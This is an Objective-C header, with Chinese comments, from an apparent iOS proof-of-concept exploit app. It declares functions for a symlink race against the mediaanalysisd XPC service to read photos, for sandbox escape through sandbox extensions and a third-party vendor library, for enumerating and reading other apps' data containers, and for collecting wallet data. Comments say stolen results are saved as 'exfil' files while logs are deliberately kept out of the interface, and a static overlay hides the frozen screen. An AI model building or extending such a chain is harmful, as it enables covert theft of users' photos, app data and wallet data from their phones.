#import <Foundation/Foundation.h>

NS_ASSUME_NONNULL_BEGIN

/// mediaanalysisd 公共 XPC TOCTOU（symlink race）照片读取 POC —— 无 UI 版本。
///
/// 来源：poc-ipa/poc/ViewController.m，已剥离 UIImageView / UILabel / setStatus 等界面。
/// 扫描进度与命中结果只写 Documents（exfil_*.png / exfil_*.txt / poc.log），
/// 不写 NSLog（避免被 setupLogCapture 捕进 LogView 页面），页面不显示任何日志。
void MediaAnalysisRaceRun(void);

NS_ASSUME_NONNULL_END

// App Group / own-container symlink + sandbox_extension_issue_file escape.
// Logs 'bridge: grants=N apps=M' to probe.log. No kernel access involved.
int sandbox_bridge_run(void);

// 0 base ok, 1 symlink errno, 2 grant errno, 3 apps, 4 listing ok, 5 docs ok
extern int g_sbxDiag[6];
const char *ls_all_bundles(void);
/// Step178：从 LaunchServices 取每个 App 的数据容器路径（malloc 串，调用方 free）。
const char *ls_container_paths(void);
// Step194：调用竞品 libuiopsersvc 的容器枚举（malloc 串，调用方 free）。
const char *sbx_vendor_enumerate(void);
// Step195：vendor 调用细节（面板日志用）。
const char *sbx_vendor_detail(void);
// Step196：后台跑 vendor 的 worse_query_run() 初始化（拿全部容器授权）。
void sbx_vendor_bootstrap(void);
const char *sbx_vendor_boot_state(void);
// Step197：授权后读文件 / 列目录 / 读容器标识（用于 LaunchServices 数据库发现）。
NSData * _Nullable sbx_read_granted_file(NSString *path, NSUInteger maxBytes);
const char * _Nullable sbx_list_granted_dir(NSString *path);
// Step219：倒序 inode 扫描（新装容器优先）。
NSString * _Nullable wq_direct_scan_containers_desc(NSString *root, NSString *component, int maxContainers, double budgetSeconds, int *outScanned, int *outFound);
NSString * _Nullable sbx_container_identifier(NSString *containerPath);
// Step201：免授权读标识 / 自适应扫描下界。
NSString * _Nullable sbx_identifier_without_grant(NSString *containerPath);
void sbx_set_scan_floor(uint64_t ino);
uint64_t sbx_scan_baseline(void);
int sbx_bootstrap_main(void);
int sbx_ds_main(void);
int sbx_kfd_sweep(void);

// 厂商沙盒逃逸/提权的诊断入口（见 MediaAnalysisRace.m 末尾说明）。
int sbx_vendor_escape_probe(void);
// 快速预热：调用厂商 worse_query_grant_path()，成功返回签发次数。
int sbx_prime_vendor(void);
// runloop 线程上跑 worse_query_run()，超时返回 -999。
int sbx_bootstrap_bg(int timeoutMs);
// 采集前的准备蒙层（主线程会被阻塞，用静态界面替代假死观感）。
void sbx_overlay_show(const char *text);
void sbx_overlay_hide(void);
// 厂商 sbx_escape 的带超时调用；-999 表示超时未返回。
int sbx_escape_try(int timeoutMs);
int sbx_escape_marker_exists(void);
void sbx_escape_marker_write(void);
void sbx_escape_marker_clear(void);
// 必须在主线程调用。
int sbx_escape_main(void);
#include <stdint.h>
// 对单个容器路径调用厂商 worse_query_grant_path()，正数=授权句柄。
int64_t sbx_wq_grant(const char *path);
const char *MediaAnalysisRaceSummary(void);
char *sbx_wq_diag(void);
char *sbx_wq_diag_path(const char *path);
char *sbx_wq_diag416(void);
// Step188：worse_query 原始原语（class 7 + part 3 + 软链），需要一个可写 App Group。
int64_t wq_symlink_grant(NSString *target);
// Step205：为本进程直接签发 sandbox 扩展（相册媒体路径用）。
int64_t sbx_issue_file_to_self(const char *cls, const char *path);

// ===========================================================================
//  Step135 — wq-direct：不依赖 MHA 身份的容器发现与读取（实现在 .m 末尾）
// ===========================================================================
// 用 fsgetpath + statfs(fsid) 扫 inode，枚举 root 下所有容器目录。
// 返回以换行分隔的容器根路径；outScanned = inode 命中数，outFound = 容器数。
// root 例：/private/var/mobile/Containers/Data/Application
// component 例：Application（用于从完整路径里定位容器 UUID 那一段）
NSString * _Nullable wq_direct_scan_containers(NSString * _Nonnull root,
                                               NSString * _Nonnull component,
                                               int maxContainers,
                                               int * _Nullable outScanned,
                                               int * _Nullable outFound);
// 授权前把 <AppGroup>/Library/Caches 软链到 target。返回 0=成功，否则 errno。
int wq_direct_link_slot(NSString * _Nonnull target);
int wq_direct_slot_count(void);

// Step222：槽位/组解析诊断（含 embedded.mobileprovision 里的真实组）
NSString * _Nullable wq_direct_slot_report(void);

/// Step228：bad_query 通道探测（iOS 15.0–16.6.1）。返回一句话诊断。
NSString * _Nullable bq_probe_paths(void);

/// Step229：钱包补采用（枚举 + 单容器授权）。
NSString * _Nullable bq_list_paths(void);
int64_t bq_grant_one(const char *path);
void bq_release_handle(int64_t handle);
NSString * _Nullable wq_direct_slot_path(int index);
// 读容器里的 .com.apple.mobile_container_manager.metadata.plist。
// 同时试 /var 与 /private/var 两种前缀；失败时 outErrno 带回最后一次 errno。
NSString * _Nullable wq_direct_read_metadata_id(NSString * _Nonnull containerPath,
                                                int * _Nullable outErrno);
// 最近一次 metadata 读操作实际用的路径（诊断用）
NSString * _Nullable wq_direct_last_metadata_path(void);

// FILZA_437: libuiopsersvc MCMFilzaDataContainerPath —— bundle id -> data container
NSString * _Nullable mcmfilza_data_container_path(NSString * _Nonnull bundleID, NSString * _Nullable * _Nullable outError);
